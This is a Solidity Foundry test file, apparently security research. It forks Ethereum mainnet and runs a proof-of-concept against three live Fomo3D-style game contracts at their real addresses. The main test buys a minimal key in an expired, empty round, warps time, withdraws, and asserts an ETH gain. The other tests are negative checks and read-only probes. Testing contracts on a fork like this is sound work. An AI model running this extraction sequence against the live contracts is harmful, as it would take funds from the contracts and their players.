// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata rpcUrl, uint256 blockNumber) external returns (uint256);
    function warp(uint256 newTimestamp) external;
    function roll(uint256 newHeight) external;
    function prank(address msgSender) external;
    function deal(address who, uint256 newBalance) external;
    function envString(string calldata name) external view returns (string memory);
    function envUint(string calldata name) external view returns (uint256);
}

interface IFomo3D {
    function activated_() external view returns (bool);
    function rID_() external view returns (uint256);
    function airDropPot_() external view returns (uint256);
    function getBuyPrice() external view returns (uint256);
    function getTimeLeft() external view returns (uint256);
    function iWantXKeys(uint256) external view returns (uint256);
    function buyXaddr(address _affCode, uint256 _team) external payable;
    function withdraw() external;
    function getPlayerVaults(uint256) external view returns (uint256,uint256,uint256);
    function round_(uint256) external view returns (
        uint256 plyr, uint256 team, uint256 end, bool ended, uint256 strt,
        uint256 keys, uint256 eth, uint256 pot, uint256 mask, uint256 ico, uint256 icoGen, uint256 icoAvg
    );
}

contract Fomo3DLiveTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    IFomo3D constant LONG = IFomo3D(0xA62142888ABa8370742bE823c1782D17A0389Da1);
    IFomo3D constant SOON = IFomo3D(0x4e8ecF79AdE5e2C49B9e30D795517A81e0Bf00B8);
    IFomo3D constant FAST = IFomo3D(0xF9bA0955b0509AC6138908cCc50d5Bd296E48D7D);

    uint256 constant PIN = 26682326;

    function setUp() public {
        string memory rpc = vm.envString("FORK_URL");
        vm.createSelectFork(rpc, vm.envUint("FORK_BLOCK"));
    }

    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);

    function test_live_long_round174_poc() public {
        uint256 rid = LONG.rID_();
        (uint256 plyr,, uint256 end, bool ended, uint256 strt, uint256 keys, uint256 eth, uint256 pot,,,,) = LONG.round_(rid);
        emit log_named_uint("rID", rid);
        emit log_named_uint("plyr", plyr);
        emit log_named_uint("end", end);
        emit log_named_uint("ended", ended ? 1 : 0);
        emit log_named_uint("strt", strt);
        emit log_named_uint("keys", keys);
        emit log_named_uint("eth", eth);
        emit log_named_uint("pot", pot);
        emit log_named_uint("timestamp", block.timestamp);
        emit log_named_uint("balance", address(LONG).balance);
        require(rid == 174, "rID != 174");
        require(plyr == 0 && !ended, "round not open-empty");
        require(block.timestamp > end, "round not expired");

        address attacker = address(0xBEEF);
        vm.deal(attacker, 1 ether);
        uint256 startBal = attacker.balance;
        uint256 buyValue = 0.00008 ether;
        vm.prank(attacker);
        LONG.buyXaddr{value: buyValue}(address(0), 1);
        (uint256 plyr2,,,,,,, uint256 pot2,,,,) = LONG.round_(rid);
        emit log_named_uint("plyr_after_buy", plyr2);
        emit log_named_uint("pot_after_buy", pot2);
        emit log_named_uint("timeleft_after_buy", LONG.getTimeLeft());
        uint256 gas1 = gasleft();

        vm.warp(block.timestamp + 31);
        vm.roll(block.number + 3);
        vm.prank(attacker);
        LONG.withdraw();
        uint256 gain = attacker.balance - startBal;
        emit log_named_uint("attacker_gain_wei", gain);
        emit log_named_uint("attacker_gain_usd_1e6", (gain * 148682440000) / 1e18 / 1e6);
        require(gain > 0, "no positive extraction");
        require(gain < 0.005 ether, "expected sub-$5 extraction at live pot");
    }

    function test_negative_unregistered_withdraw_cannot_extract(address who) public {
        if (who == address(0) || who == address(LONG) || who == address(0xBEEF)) return;
        vm.deal(who, 1 ether);
        uint256 beforeBal = who.balance;
        vm.prank(who);
        try LONG.withdraw() {
            require(who.balance <= beforeBal, "unregistered withdraw extracted ETH");
        } catch {}
    }

    function test_negative_buy_below_min_or_void() public {
        // Attacker buying a minimal 1-key with a fresh address is the positive path; a zero-value buy must fail.
        address a = address(0xCAFE);
        vm.deal(a, 1 ether);
        vm.prank(a);
        try LONG.buyXaddr{value: 0}(address(0), 1) {
            revert("zero-value buy unexpectedly succeeded");
        } catch {}
    }

    function test_view_fast_soon_pots() public {
        uint256 r = FAST.rID_();
        (uint256 p,, uint256 e, bool en,,,, uint256 pot,,,,) = FAST.round_(r);
        emit log_named_uint("fast_rID", r);
        emit log_named_uint("fast_plyr", p);
        emit log_named_uint("fast_end", e);
        emit log_named_uint("fast_ended", en ? 1 : 0);
        emit log_named_uint("fast_pot", pot);
        emit log_named_uint("fast_balance", address(FAST).balance);
        uint256 s = SOON.rID_();
        (uint256 ps,, uint256 es, bool ens,,,, uint256 pots,,,,) = SOON.round_(s);
        emit log_named_uint("soon_rID", s);
        emit log_named_uint("soon_plyr", ps);
        emit log_named_uint("soon_end", es);
        emit log_named_uint("soon_ended", ens ? 1 : 0);
        emit log_named_uint("soon_pot", pots);
        emit log_named_uint("soon_balance", address(SOON).balance);
    }

    function test_fast_soon_buy_probe() public {
        address a = address(0xF00D);
        vm.deal(a, 1 ether);
        uint256 beforeBal = a.balance;
        vm.prank(a);
        try FAST.buyXaddr{value: 0.0001 ether}(address(0), 1) {
            emit log_named_uint("fast_buy_success", 1);
            emit log_named_uint("fast_after_rID", FAST.rID_());
        } catch {
            emit log_named_uint("fast_buy_success", 0);
        }
        uint256 b2 = a.balance;
        emit log_named_uint("fast_spend_wei", beforeBal - b2);
        uint256 sb = a.balance;
        vm.prank(a);
        try SOON.buyXaddr{value: 0.0001 ether}(address(0), 1) {
            emit log_named_uint("soon_buy_success", 1);
            emit log_named_uint("soon_after_rID", SOON.rID_());
        } catch {
            emit log_named_uint("soon_buy_success", 0);
        }
        emit log_named_uint("soon_spend_wei", sb - a.balance);
    }
}
